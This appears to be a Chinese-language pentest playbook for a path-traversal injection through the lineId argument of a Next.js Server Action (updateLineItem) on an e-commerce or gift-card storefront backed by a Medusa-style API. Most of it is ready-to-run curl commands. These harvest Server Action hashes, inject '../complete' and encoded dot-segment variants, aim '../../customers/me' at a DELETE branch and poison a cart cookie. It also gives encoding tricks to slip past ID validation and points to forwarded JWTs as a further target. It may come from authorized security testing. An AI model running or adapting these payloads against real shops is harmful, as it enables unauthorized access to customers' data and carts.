# Next.js Server Action updateLineItem：lineId 服务端路径注入（dot-segment 归一化）

## 适用面 / 前置条件

- 目标为 Next.js App Router 前端 + 独立 Medusa 风格 API 域（`api.<target>`）的电商/礼品卡平台，BFF 侧用 Server Action 代理 `/store/*` 请求。
- **零账号**：匿名会话即可，BFF 会自己签发购物车 cookie（`_apg_cart=cart_<ULID>`），并**在服务端持有 publishable key**，客户端无需提供任何 key。
- 需要先在购物车里至少放一个 line item，才能拿到真实 `lineId`。
- `curl` 必须 `--noproxy '*'` 直连（走本机代理会改写响应体/路径 → 假阴性）。

## 0) 取当轮 Next-Action ID（关键，随构建轮换，绝对不要抄死值）

```bash
T=https://<target>
curl -sS --noproxy '*' "$T/cart" -o cart.html
# 从 HTML 引用的 /_next/static/chunks/*.js 里 grep 动作引用，例如：
#   grep -oE '[0-9a-f]{40,42}' chunk.js | sort -u
# 或在页面 RSC payload 中找 "Next-Action" 对应的两个动作：
#   addToCart    -> 用于建车/加行
#   updateLineItem -> 用于改数量（本条注入点）
```

本文验证时的取值（仅供对照，实际必须现取）：
- `addToCart`：`400b462dc0762ad5872119ac0bd7a1b6d370f52317`
- `updateLineItem`：`70585d27d581011ad6360aff2752a47f5783638ad5`

## 1) 建车并取得真实 lineId

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -m 30 -A "$UA" -c cookies.txt -D add.hdr \
  -X POST "$T/cart" \
  -H 'Next-Action: <addToCart hash>' \
  -H 'Accept: text/x-component' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-binary '[{"offerId":"<真实在售 offerId>","quantity":1,"locale":"en"}]' \
  -o add.body
```

判据：`200` 且响应头 `Set-Cookie: _apg_cart=cart_...`；响应体（或随后 `GET /api/cart/summary`）给出 `lineId`（形如 `li_...`）。

## 2) 基线：lineId 被直接拼进 api 侧路径

```bash
curl -sk --noproxy '*' -m 30 -A "$UA" -b cookies.txt -c cookies.txt -D base.hdr \
  -X POST "$T/cart" \
  -H 'Next-Action: <updateLineItem hash>' \
  -H 'Accept: text/x-component' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-binary '["<lineId>",1,"en"]' \
  -o base.body
```

期望：`200`，正常更新数量。此时服务端向
`https://api.<target>/store/carts/{cart}/line-items/{lineId}` 发请求。

## 3) 主判据：lineId 里塞 `../`，看是否被归一化

```bash
for LID in '../complete' '../%63omplete' '..%2fcomplete' './../complete'; do
  echo "=== $LID ==="
  curl -sk --noproxy '*' -m 30 -A "$UA" -b cookies.txt \
    -X POST "$T/cart" \
    -H 'Next-Action: <updateLineItem hash>' \
    -H 'Accept: text/x-component' \
    -H 'Content-Type: text/plain;charset=UTF-8' \
    --data-binary "[\"$LID\",1,\"en\"]" \
    -w '\n[%{http_code} %{size_download}B]\n'
done
```

**成立判据（二选一即可）**：
1. 响应不再是「line item 不存在 / line item id 非法」类错误，而是与 `/store/carts/{cart}/complete` 路径族一致的业务响应（说明请求已打到别的路由）；
2. `../%63omplete` 与 `../complete` 行为一致（说明是**服务端**做 dot-segment 归一化，而不是客户端提前转义）。

本次实测：`../complete`、`../%63omplete` 等变体均未返回路径非法错误，服务端确实向
`api.<target>/store/carts/{cart}/line-items/../...` 发起请求并完成归一化。

## 4) 负向边界（决定定级，必须做）

```bash
# quantity=null 会切到 DELETE 分支
curl -sk --noproxy '*' -m 30 -A "$UA" -b cookies.txt \
  -X POST "$T/cart" \
  -H 'Next-Action: <updateLineItem hash>' \
  -H 'Accept: text/x-component' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-binary '["../../customers/me",null,"en"]' -w '\n[%{http_code} %{size_download}B]\n'

# 旁证：summary 接口的 cookie 值同样可注入点段
curl -sk --noproxy '*' -b '_apg_cart=<cart>/../../customers/me' "$T/api/cart/summary"
```

本次实测：13 个越界变体全部同形返回 `{"count":0,"total":0,"currency":null}`，说明越界读被 controller 层塌缩，**未取得跨租户数据** → 只能定 medium。

原因：SDK 把请求体锁死为 `{quantity}`，越界到非 cart 资源时响应统一塌缩；要升级为数据面影响，需要找到「请求体可控且目标路由吃这个 body」的组合。

## 常见失败原因

1. **404 / `Server Action not found`**：`Next-Action` 哈希过期（每次构建都换）。重新从 `/cart` 的 chunk / RSC payload 取，不要用本文示例值。
2. **400 `Invalid line item id`**：有的版本会在 SDK 层做 `li_` 前缀校验；此时试 `%2e%2e%2f`、`..%2f`、`/.%2f` 等编码变体，或改从 `lineId` 尾部拼接。
3. **响应恒为空车**：说明命中了 controller 的塌缩分支（越界到非 cart 资源），这本身就是「路径注入成立但影响受限」的证据，不要报成未命中。
4. **`code=000` / TLS EOF**：走了本机代理。加 `--noproxy '*'`。
5. **`_apg_jwt` 被当成攻击面**：BFF 会把 `_apg_jwt` 作为 `Authorization: Bearer` 转发给 api，而客户端自带的 `Authorization` / `x-publishable-api-key` 头**均不转发** —— 这是同一条代理链的凭据转发面，可另行评估。